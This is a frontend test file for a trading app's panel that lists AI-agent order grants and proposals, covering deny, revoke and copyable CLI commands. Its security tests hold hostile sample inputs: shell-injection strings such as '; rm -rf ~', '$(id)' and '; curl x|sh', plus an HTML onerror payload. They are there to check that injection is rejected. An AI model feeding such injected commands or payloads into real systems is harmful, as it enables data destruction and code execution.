import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import { act, fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import { createMemoryRouter, RouterProvider } from "react-router-dom";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import {
  cancelCommand, confirmCommand, denyProposal, type Grant, listGrants, listProposals, openOrdersCommand, type Proposal,
  revokeGrant, revokeKeyGrants, type RevokeResult, showProposal,
} from "../src/api/exportAct";
import { type Envelope, setTransport, type Transport } from "../src/api/transport";
import { Layout } from "../src/components/Layout";
import { I18nProvider, LOCALE_KEY } from "../src/lib/i18n";
import { en } from "../src/locales/en";
import { vi as viMessages } from "../src/locales/vi";
import { Connections } from "../src/pages/Connections";

vi.mock("../src/api/desktop", () => ({ isDesktop: () => false }));

// Fixtures in the shapes of `Grant.to_dict` (with `usage`), `Proposal.to_dict` and `export act revoke`
// (vector_trading/services/export/act_model.py, cli/commands/export_act.py). Made-up ids only.
const KEY_ROW = {
  id: "k_0a1b2c3d4e", name: "assistant", hint: "wxyz", topics: ["orders"], origins: [], created_at: "2026-11-30T08:00:00Z",
  expires_at: null, state: "active", last_used_at: null, last_ip: null, last_origin: null, last_user_agent: null, use_count: 0,
};

const GRANT: Grant = {
  id: "g_00aa11bb22", key_id: "k_0a1b2c3d4e", account: "fake:demo", mode: "dry-run", allow_cancel: false,
  max_order_value: "500", max_orders_per_day: 5, max_notional_per_day: "2000", max_pending: 3,
  symbols: {
    BTCUSDT: { base: "BTC", quote: "USDT", max_qty: "0.01" },
    ETHUSDT: { base: "ETH", quote: "USDT", max_qty: "0.5" },
  },
  quote: "USDT", tifs: ["GTC", "IOC", "FOK", "DAY"], created_at: "2026-11-30T08:00:00Z", expires_at: "2026-12-01T08:00:00Z",
  revoked_at: null, state: "active", usage: { orders: 1, notional: "100", pending: 2 },
};
const GRANT2: Grant = { ...GRANT, id: "g_33cc44dd55", account: "fake:other", mode: "send", symbols: { SOLUSDT: { base: "SOL", quote: "USDT", max_qty: "3" } } };

const future = () => new Date(Date.now() + 4 * 60_000).toISOString().replace(/\.\d{3}Z$/, "Z");
const proposal = (id: string, over: Partial<Proposal> = {}): Proposal => ({
  id, key_id: "k_0a1b2c3d4e", grant_id: GRANT.id, account: "fake:demo", action: "order", request_id: "req-00000001",
  mode: "dry-run", quote: "USDT", symbol: "BTCUSDT", side: "BUY", type: "LIMIT", qty: "0.01", limit_price: "25000",
  tif: "GTC", reduce_only: false, target: null, client_order_id: `mcp-${id}`, order_value: "250", state: "PENDING",
  created_at: "2026-11-30T09:00:00Z", expires_at: future(), decided_at: null, decided_by: null, outcome: null, ...over,
});
const P1 = "p0123456789ab";
const P2 = "pba9876543210";
const SENT = "p00000000aaaa";

const ok = (data: unknown, schema: string): Envelope => ({ ok: true, schema, data });
const fail = (code: string, message: string): Envelope => ({ ok: false, schema: "vt.error.v1", error: { code, message } });

let seen: string[][] = [];
let grants: Grant[] = [];
let proposals: Proposal[] = [];
let onRevoke: (argv: string[]) => Envelope | Promise<Envelope> = () => ok({ revoked: [], voided: [], in_flight: [], maybe_open: [] }, "vt.export.act.revoke.v1");
let onDeny: (argv: string[]) => Envelope | Promise<Envelope> = (argv) => ok({ proposal: { ...proposal(argv[3]!), state: "DENIED" }, calls: [] }, "vt.export.action.v1");
let failLists = false;

function answer(argv: string[]): Envelope | Promise<Envelope> {
  const path = argv.slice(0, 3).join(" ");
  if (path === "export keys list") return ok({ keys: [KEY_ROW] }, "vt.export.keys.v1");
  if (failLists && (path === "export act list" || path === "export actions list")) return fail("INTERNAL", "the store is locked");
  if (path === "export act list") return ok({ grants }, "vt.export.act.grants.v1");
  if (path === "export actions list") return ok({ proposals }, "vt.export.actions.v1");
  if (path === "export act revoke") return onRevoke(argv);
  if (path === "export actions deny") return onDeny(argv);
  if (path === "export actions show") {
    return ok({ proposal: proposal(argv[3]!), calls: [{ seq: 7, at: "2026-11-30T09:00:00Z", key_id: KEY_ROW.id, tool: "propose_order", proposal_id: argv[3], result: "ok", peer: "127.0.0.1", detail: {} }] }, "vt.export.action.v1");
  }
  return fail("USAGE", "unknown");
}

const transport: Transport = {
  run: async (argv) => {
    seen.push(argv);
    return answer(argv);
  },
  stream: () => ({ cancel() {}, done: Promise.resolve(ok({}, "")) }),
};

const sent = (...prefix: string[]) => seen.filter((argv) => prefix.every((part, i) => argv[i] === part));
const writes = vi.fn(async (_text: string) => undefined);

function setup(locale: "en" | "vi" = "en") {
  localStorage.setItem(LOCALE_KEY, locale);
  const qc = new QueryClient({ defaultOptions: { queries: { retry: false } } });
  const router = createMemoryRouter(
    [{ element: <Layout />, children: [{ path: "/connections", element: <Connections /> }] }],
    { initialEntries: ["/connections"] },
  );
  render(
    <I18nProvider>
      <QueryClientProvider client={qc}>
        <RouterProvider router={router} />
      </QueryClientProvider>
    </I18nProvider>,
  );
  return { qc };
}

const panel = () => screen.getByRole("region", { name: en["acting.title"] });
const grantsTable = async () => within(panel()).findByRole("table", { name: en["acting.grants"] });
const proposalsTable = async () => within(panel()).findByRole("table", { name: en["acting.proposals"] });
const row = (table: HTMLElement, attr: string, id: string) => table.querySelector<HTMLElement>(`tr[data-${attr}="${id}"]`)!;
const refetch = async (qc: QueryClient) => act(async () => { await qc.refetchQueries(); });

beforeEach(() => {
  seen = [];
  grants = [GRANT, GRANT2];
  proposals = [proposal(P1), proposal(P2, { symbol: "ETHUSDT", qty: "0.5", limit_price: "2000", tif: "IOC", order_value: "1000" })];
  onRevoke = () => ok({ revoked: [], voided: [], in_flight: [], maybe_open: [] }, "vt.export.act.revoke.v1");
  onDeny = (argv) => ok({ proposal: { ...proposal(argv[3]!), state: "DENIED" }, calls: [] }, "vt.export.action.v1");
  failLists = false;
  localStorage.clear();
  setTransport(transport);
  writes.mockClear();
  Object.defineProperty(navigator, "clipboard", { value: { writeText: writes }, configurable: true });
});

afterEach(() => {
  // No path of this file ever sends an argv that confirms a proposal or creates a grant.
  for (const argv of seen) {
    expect(argv.some((a) => a.includes("confirm") || a.includes("grant"))).toBe(false);
  }
  setTransport(null);
  vi.restoreAllMocks();
});

describe("exportAct API", () => {
  it("sends each gateway command with --json and has no confirm or grant function", async () => {
    await listGrants(true);
    await listProposals({ state: "PENDING", key: KEY_ROW.id, limit: 20 });
    await revokeGrant(GRANT.id);
    await revokeKeyGrants(KEY_ROW.id);
    await denyProposal(P1);
    await showProposal(P1);
    expect(seen).toEqual([
      ["export", "act", "list", "--all", "--json"],
      ["export", "actions", "list", "--state", "PENDING", "--key", KEY_ROW.id, "--limit", "20", "--json"],
      ["export", "act", "revoke", GRANT.id, "--json"],
      ["export", "act", "revoke", "--key", KEY_ROW.id, "--json"],
      ["export", "actions", "deny", P1, "--json"],
      ["export", "actions", "show", P1, "--json"],
    ]);
    const api = await import("../src/api/exportAct");
    const functions = Object.keys(api).filter((name) => typeof (api as Record<string, unknown>)[name] === "function").sort();
    expect(functions).toEqual([
      "actionsLog", "cancelCommand", "confirmCommand", "denyProposal", "listGrants", "listProposals", "openOrdersCommand",
      "revokeAll", "revokeGrant", "revokeKeyGrants", "showProposal", "useGrants", "useProposal", "useProposals",
    ]);
  });

  it("refuses an id that could be read as an option, and sends nothing", async () => {
    await expect(revokeGrant("--all")).rejects.toThrow(/nothing was sent/);
    await expect(revokeKeyGrants("--all")).rejects.toThrow(/nothing was sent/);
    await expect(denyProposal("-h")).rejects.toThrow(/nothing was sent/);
    await expect(showProposal(`${P1} x`)).rejects.toThrow(/nothing was sent/);
    expect(seen).toEqual([]);
  });

  it("builds a copied command only from values in the store's formats", () => {
    expect(confirmCommand(P1)).toBe(`vth export actions confirm ${P1}`);
    expect(cancelCommand("fake:demo", `mcp-${SENT}`)).toBe(`vth connectors cancel fake:demo --client-order-id mcp-${SENT}`);
    expect(openOrdersCommand("binance:main.1")).toBe("vth connectors orders binance:main.1 --open");
    for (const bad of [`${P1}; rm -rf ~`, `${P1}\n`, "$(id)", `--yes`, `${P1} --json`, "P0123456789AB"]) {
      expect(confirmCommand(bad)).toBeNull();
    }
    for (const bad of ["fake:demo;id", "fake:$(id)", "-x:demo", "fake:demo --live", "fake:`id`", "fake:a b", "fake:demo\nid", "fake:'a'"]) {
      expect(cancelCommand(bad, `mcp-${SENT}`)).toBeNull();
      expect(openOrdersCommand(bad)).toBeNull();
    }
    expect(cancelCommand("fake:demo", "mcp-x; id")).toBeNull();
    expect(cancelCommand("fake:demo", "--all")).toBeNull();
  });
});

describe("ActingPanel", () => {
  it("renders the grants and proposals below the keys", async () => {
    setup();
    const grantRows = await grantsTable();
    const page = document.body.textContent ?? "";
    expect(page.indexOf(en["connections.keys"])).toBeLessThan(page.indexOf(en["acting.title"]));
    expect(within(panel()).getByText(en["acting.notice"])).toBeInTheDocument();
    expect(within(panel()).getByText(/^vth export act grant KEY ACCOUNT --symbol SYMBOL=MAX_QTY/)).toBeInTheDocument();
    const g = row(grantRows, "grant", GRANT.id);
    expect(within(g).getByText("assistant")).toBeInTheDocument();
    expect(within(g).getByText("fake:demo")).toBeInTheDocument();
    expect(within(g).getByText("DRY RUN")).toBeInTheDocument();
    expect(within(row(grantRows, "grant", GRANT2.id)).getByText("SEND")).toBeInTheDocument();
    expect(within(g).getByText("1/5 orders, 100 USDT, 2/3 pending")).toBeInTheDocument();
    expect(within(g).getByText("active")).toBeInTheDocument();
    const props = await proposalsTable();
    expect(row(props, "proposal", P1)).toBeTruthy();
    expect(row(props, "proposal", P2)).toBeTruthy();
    expect(sent("export", "act", "list")[0]).toEqual(["export", "act", "list", "--all", "--json"]);
  });

  it("shows each symbol of a grant with its max qty, and the limits in the quote currency", async () => {
    setup();
    const g = row(await grantsTable(), "grant", GRANT.id);
    const symbols = within(g).getByRole("list", { name: `Symbols of ${GRANT.id}` });
    expect(within(symbols).getAllByRole("listitem").map((li) => li.textContent)).toEqual(["BTCUSDT ≤ 0.01", "ETHUSDT ≤ 0.5"]);
    expect(within(g).getByText("500 USDT")).toBeInTheDocument();
    expect(within(g).getByText("2000 USDT")).toBeInTheDocument();
  });

  it("shows a proposal as BUY LIMIT with its time in force and its value in the quote currency", async () => {
    setup();
    const props = await proposalsTable();
    const p2 = row(props, "proposal", P2);
    expect(within(p2).getByText("BUY LIMIT 0.5 ETHUSDT @ 2000 IOC")).toBeInTheDocument();
    expect(within(p2).getByText("1000 USDT")).toBeInTheDocument();
    expect(within(row(props, "proposal", P1)).getByText("BUY LIMIT 0.01 BTCUSDT @ 25000 GTC")).toBeInTheDocument();
  });

  it("shows the outcome code or the ack status, and no time left once decided", async () => {
    proposals = [
      proposal(P1, { state: "FAILED", outcome: { code: "CONNECTOR_REJECTED", message: "x" } }),
      proposal(SENT, { state: "SENT", outcome: { status: "NEW", duplicate: false, venue_order_id: "123" } }),
    ];
    setup();
    const props = await proposalsTable();
    expect(within(row(props, "proposal", P1)).getByText("CONNECTOR_REJECTED")).toBeInTheDocument();
    expect(within(row(props, "proposal", SENT)).getByText("NEW 123")).toBeInTheDocument();
    expect(within(row(props, "proposal", P1)).queryByRole("button", { name: `Deny ${P1}` })).toBeNull();
  });

  it("has no input for a side, an order type or a reference price", async () => {
    setup();
    await proposalsTable();
    expect(panel().querySelectorAll("input, select, textarea")).toHaveLength(0);
    expect(within(panel()).queryByLabelText(/side|order type|reference price/i)).toBeNull();
  });

  it("Deny sends export actions deny <id> --json and says it was denied", async () => {
    const { qc } = setup();
    const props = await proposalsTable();
    fireEvent.click(within(row(props, "proposal", P1)).getByRole("button", { name: `Deny ${P1}` }));
    await waitFor(() => expect(sent("export", "actions", "deny")).toEqual([["export", "actions", "deny", P1, "--json"]]));
    expect(await within(row(props, "proposal", P1)).findByText(en["acting.denied"])).toBeInTheDocument();
    void qc;
  });

  it("a double click on Deny sends once", async () => {
    let release: () => void = () => {};
    onDeny = (argv) => new Promise((done) => { release = () => done(ok({ proposal: { ...proposal(argv[3]!), state: "DENIED" }, calls: [] }, "vt.export.action.v1")); });
    setup();
    const button = within(row(await proposalsTable(), "proposal", P1)).getByRole("button", { name: `Deny ${P1}` });
    fireEvent.click(button);
    fireEvent.click(button);
    await waitFor(() => expect(sent("export", "actions", "deny")).toHaveLength(1));
    await act(async () => release());
    expect(sent("export", "actions", "deny")).toHaveLength(1);
  });

  it("a deny that fails is shown as a failure", async () => {
    onDeny = () => fail("ACT_STATE", "the proposal is EXPIRED, not PENDING");
    setup();
    const p1 = row(await proposalsTable(), "proposal", P1);
    fireEvent.click(within(p1).getByRole("button", { name: `Deny ${P1}` }));
    expect(await within(p1).findByText("The deny failed: the proposal is EXPIRED, not PENDING")).toBeInTheDocument();
    expect(within(p1).queryByText(en["acting.denied"])).toBeNull();
  });

  it("a deny answer whose proposal is not DENIED is not shown as denied", async () => {
    onDeny = (argv) => ok({ proposal: { ...proposal(argv[3]!), state: "EXPIRED" }, calls: [] }, "vt.export.action.v1");
    setup();
    const p1 = row(await proposalsTable(), "proposal", P1);
    fireEvent.click(within(p1).getByRole("button", { name: `Deny ${P1}` }));
    expect(await within(p1).findByText("The deny answer shows the state EXPIRED, not DENIED.")).toBeInTheDocument();
    expect(within(p1).queryByText(en["acting.denied"])).toBeNull();
  });

  it("a deny answer for another proposal is not shown as denied", async () => {
    onDeny = () => ok({ proposal: { ...proposal(P2), state: "DENIED" }, calls: [] }, "vt.export.action.v1");
    setup();
    const p1 = row(await proposalsTable(), "proposal", P1);
    fireEvent.click(within(p1).getByRole("button", { name: `Deny ${P1}` }));
    expect(await within(p1).findByText(/^The deny answer shows the state /)).toBeInTheDocument();
    expect(within(p1).queryByText(en["acting.denied"])).toBeNull();
  });

  it("a row action acts on its own row after a refresh reorders the table", async () => {
    const { qc } = setup();
    let props = await proposalsTable();
    expect(props.querySelectorAll("tbody tr")[0]!.getAttribute("data-proposal")).toBe(P1);
    proposals = [proposals[1]!, proposals[0]!];
    await refetch(qc);
    props = await proposalsTable();
    await waitFor(() => expect(props.querySelectorAll("tbody tr")[0]!.getAttribute("data-proposal")).toBe(P2));
    const first = props.querySelectorAll<HTMLElement>("tbody tr")[0]!;
    fireEvent.click(within(first).getByRole("button", { name: /^Deny / }));
    await waitFor(() => expect(sent("export", "actions", "deny")).toEqual([["export", "actions", "deny", P2, "--json"]]));
  });

  it("Copy confirm command puts the exact command on the clipboard and sends nothing", async () => {
    setup();
    const p1 = row(await proposalsTable(), "proposal", P1);
    const before = seen.length;
    fireEvent.click(within(p1).getByRole("button", { name: `Copy confirm command for ${P1}` }));
    await waitFor(() => expect(writes).toHaveBeenCalledWith(`vth export actions confirm ${P1}`));
    expect(seen.slice(before).filter((argv) => argv[0] === "export" && argv[1] !== "keys" && argv[2] !== "list")).toEqual([]);
  });

  it("offers no confirm command for a proposal id outside the store's format", async () => {
    proposals = [proposal("p0123456789ab; curl x|sh")];
    setup();
    const props = await proposalsTable();
    expect(within(props).queryByRole("button", { name: /Copy confirm command/ })).toBeNull();
    expect(within(props).getByText(en["acting.noCommand"])).toBeInTheDocument();
  });

  it("renders server text as text, never as markup", async () => {
    proposals = [proposal(P1, { account: "<img src=x onerror=alert(1)>", symbol: "<b>X</b>" })];
    setup();
    const props = await proposalsTable();
    expect(props.querySelector("img, b")).toBeNull();
    expect(within(props).getByText("<img src=x onerror=alert(1)>")).toBeInTheDocument();
  });

  it("Stop all acting sends revoke --all only after the dialog, and keeps in-flight and maybe-open orders on screen", async () => {
    const result: RevokeResult = {
      revoked: [GRANT.id, GRANT2.id],
      voided: [P1],
      in_flight: [proposal(P2, { state: "CONFIRMED" })],
      maybe_open: [proposal(SENT, { state: "SENT", account: "fake:other", tif: "GTC" })],
    };
    onRevoke = () => ok(result, "vt.export.act.revoke.v1");
    const { qc } = setup();
    await grantsTable();
    fireEvent.click(within(panel()).getByRole("button", { name: en["acting.stopAll"] }));
    const dialog = await screen.findByRole("dialog");
    expect(sent("export", "act", "revoke")).toEqual([]);
    fireEvent.click(within(dialog).getByRole("button", { name: en["acting.stopAllConfirm"] }));
    await waitFor(() => expect(sent("export", "act", "revoke")).toEqual([["export", "act", "revoke", "--all", "--json"]]));
    const box = await screen.findByRole("status", { name: en["acting.stopResult"] });
    expect(within(box).getByText("Revoked 2 grant(s); voided 1 pending proposal(s).")).toBeInTheDocument();
    const inFlight = within(box).getByRole("list", { name: en["acting.inFlight"] });
    expect(within(inFlight).getByText(P2)).toBeInTheDocument();
    const open = within(box).getByRole("list", { name: en["acting.maybeOpen"] });
    expect(within(open).getByText(`vth connectors cancel fake:other --client-order-id mcp-${SENT}`)).toBeInTheDocument();
    fireEvent.click(within(open).getByRole("button", { name: `Copy the cancel command for ${SENT}` }));
    await waitFor(() => expect(writes).toHaveBeenCalledWith(`vth connectors cancel fake:other --client-order-id mcp-${SENT}`));

    // The next refreshes do not hide the result: only Dismiss does.
    grants = grants.map((g) => ({ ...g, state: "revoked", revoked_at: "2026-11-30T10:00:00Z" }));
    await refetch(qc);
    await refetch(qc);
    expect(screen.getByRole("status", { name: en["acting.stopResult"] })).toBeInTheDocument();
    expect(within(screen.getByRole("list", { name: en["acting.maybeOpen"] })).getByText(SENT)).toBeInTheDocument();
    fireEvent.click(within(box).getByRole("button", { name: en["acting.dismiss"] }));
    expect(screen.queryByRole("status", { name: en["acting.stopResult"] })).toBeNull();
    expect(sent("export", "act", "revoke")).toHaveLength(1);
  });

  it("closing the Stop all dialog sends nothing", async () => {
    setup();
    await grantsTable();
    fireEvent.click(within(panel()).getByRole("button", { name: en["acting.stopAll"] }));
    fireEvent.click(within(await screen.findByRole("dialog")).getByRole("button", { name: en["acting.cancel"] }));
    expect(screen.queryByRole("dialog")).toBeNull();
    expect(sent("export", "act", "revoke")).toEqual([]);
  });

  it("a Stop all that fails is shown as a failure, never as success", async () => {
    onRevoke = () => fail("INTERNAL", "database is locked");
    setup();
    await grantsTable();
    fireEvent.click(within(panel()).getByRole("button", { name: en["acting.stopAll"] }));
    const dialog = await screen.findByRole("dialog");
    fireEvent.click(within(dialog).getByRole("button", { name: en["acting.stopAllConfirm"] }));
    const box = await screen.findByRole("status", { name: en["acting.stopResult"] });
    expect(within(box).getByText("The revoke failed; acting may not be stopped: database is locked")).toBeInTheDocument();
    expect(within(box).queryByText(/^Revoked /)).toBeNull();
    expect(sent("export", "act", "revoke")).toHaveLength(1);
  });

  it("Revoke on a row revokes that grant after its dialog", async () => {
    onRevoke = (argv) => ok({ revoked: [argv[3]], voided: [], in_flight: [], maybe_open: [] }, "vt.export.act.revoke.v1");
    setup();
    const g2 = row(await grantsTable(), "grant", GRANT2.id);
    fireEvent.click(within(g2).getByRole("button", { name: `Revoke ${GRANT2.id}` }));
    expect(sent("export", "act", "revoke")).toEqual([]);
    const dialog = await screen.findByRole("dialog");
    const confirmButton = within(dialog).getByRole("button", { name: en["acting.revokeConfirm"] });
    fireEvent.click(confirmButton);
    fireEvent.click(confirmButton);
    const box = await screen.findByRole("status", { name: `Revoke ${GRANT2.id}: result` });
    expect(within(box).getByText("Revoked 1 grant(s); voided 0 pending proposal(s).")).toBeInTheDocument();
    expect(sent("export", "act", "revoke")).toEqual([["export", "act", "revoke", GRANT2.id, "--json"]]);
  });

  it("a revoke that revoked nothing is not shown as success", async () => {
    setup();
    const g = row(await grantsTable(), "grant", GRANT.id);
    fireEvent.click(within(g).getByRole("button", { name: `Revoke ${GRANT.id}` }));
    fireEvent.click(within(await screen.findByRole("dialog")).getByRole("button", { name: en["acting.revokeConfirm"] }));
    const box = await screen.findByRole("status", { name: `Revoke ${GRANT.id}: result` });
    expect(within(box).getByText(en["acting.notRevoked"])).toBeInTheDocument();
    expect(within(box).queryByText(/^Revoked /)).toBeNull();
  });

  it("marks the rows as out of date when a refresh fails", async () => {
    const { qc } = setup();
    await proposalsTable();
    expect(within(panel()).queryAllByRole("alert")).toHaveLength(0);
    failLists = true;
    await refetch(qc);
    await waitFor(() => expect(within(panel()).getAllByRole("alert")).toHaveLength(2));
    const alerts = within(panel()).getAllByRole("alert");
    for (const alert of alerts) expect(alert.textContent).toMatch(/^Refresh failed; the rows below are from \d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ and may be out of date: the store is locked$/);
    expect(panel().querySelectorAll('[data-stale="true"]')).toHaveLength(2);
    failLists = false;
    await refetch(qc);
    await waitFor(() => expect(within(panel()).queryAllByRole("alert")).toHaveLength(0));
  });

  const many = (n: number) => Array.from({ length: n }, (_, i) => proposal(`p${i.toString(16).padStart(12, "0")}`, { state: "DENIED" }));

  it("says only the newest 200 are shown when the answer holds 200 proposals", async () => {
    proposals = many(200);
    setup();
    const props = await proposalsTable();
    expect(props.querySelectorAll("tbody tr")).toHaveLength(200);
    expect(within(panel()).getByText(en["acting.capped"].replace("{n}", "200"))).toBeInTheDocument();
    expect(sent("export", "actions", "list")[0]).toEqual(["export", "actions", "list", "--limit", "200", "--json"]);
  });

  it("does not say so at 199 proposals", async () => {
    proposals = many(199);
    setup();
    const props = await proposalsTable();
    expect(props.querySelectorAll("tbody tr")).toHaveLength(199);
    expect(within(panel()).queryByText(/Only the newest/)).toBeNull();
  });

  it("opens the calls log of a proposal", async () => {
    setup();
    const p1 = row(await proposalsTable(), "proposal", P1);
    fireEvent.click(within(p1).getByRole("button", { name: `Calls of ${P1}` }));
    const calls = await within(panel()).findByRole("table", { name: `Calls of ${P1}` });
    expect(within(calls).getByText("propose_order")).toBeInTheDocument();
    expect(sent("export", "actions", "show")).toEqual([["export", "actions", "show", P1, "--json"]]);
  });

  it("refreshes every 5 s", async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    try {
      setup();
      await grantsTable();
      const before = sent("export", "actions", "list").length;
      await act(async () => { await vi.advanceTimersByTimeAsync(5100); });
      expect(sent("export", "actions", "list").length).toBeGreaterThan(before);
    } finally {
      vi.useRealTimers();
    }
  });

  it("shows the Vietnamese strings", async () => {
    setup("vi");
    expect(await screen.findByRole("region", { name: viMessages["acting.title"] })).toBeInTheDocument();
    expect(screen.getByText(viMessages["acting.notice"])).toBeInTheDocument();
  });
});

describe("acting strings", () => {
  it("has a Vietnamese string for every English acting key", () => {
    const keys = Object.keys(en).filter((k) => k.startsWith("acting."));
    expect(keys.length).toBeGreaterThan(40);
    for (const key of keys) {
      const text = (viMessages as Record<string, string>)[key];
      expect(typeof text === "string" && text.length > 0, key).toBe(true);
    }
  });
});
